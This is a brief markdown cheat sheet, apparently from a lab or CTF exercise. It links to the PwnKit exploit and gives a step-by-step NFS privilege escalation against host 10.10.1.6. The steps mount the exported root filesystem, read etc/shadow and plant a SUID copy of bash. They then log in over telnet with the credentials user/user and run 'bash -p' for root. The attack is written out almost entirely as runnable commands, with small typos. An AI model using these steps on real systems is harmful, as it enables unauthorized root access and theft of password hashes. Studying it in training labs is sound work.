
## Pwnkit

[https://github.com/ly4k/PwnKit](https://github.com/ly4k/PwnKit)

## NFS

- find target

```bash
nmap -sn 10.10.10.*
```

- scan

```bash
nmap 10.10.1.6
```

- install nfs-common

```bash
sudo apt install nfs-common
```

- show mount

```bash
showmount -e 10.10.1.6
```

- mount

```bash
sudo mount -t nfs 10.10.1.6:/ /mnt
```

- cd mnt

```bash
cd mnt
```

- cat shadow

```bash
sudo cat etc/shadow
```

- copy bash

```bash
cp /bin/bash .
```

- set south bash

```bash
sudo chmod 4755 /mnt/bin/bash
```

- telent then privilege escalation

```bash
telnet 10.10.1.6
user: user
password:user

$ /bin/bash -p
$ id
```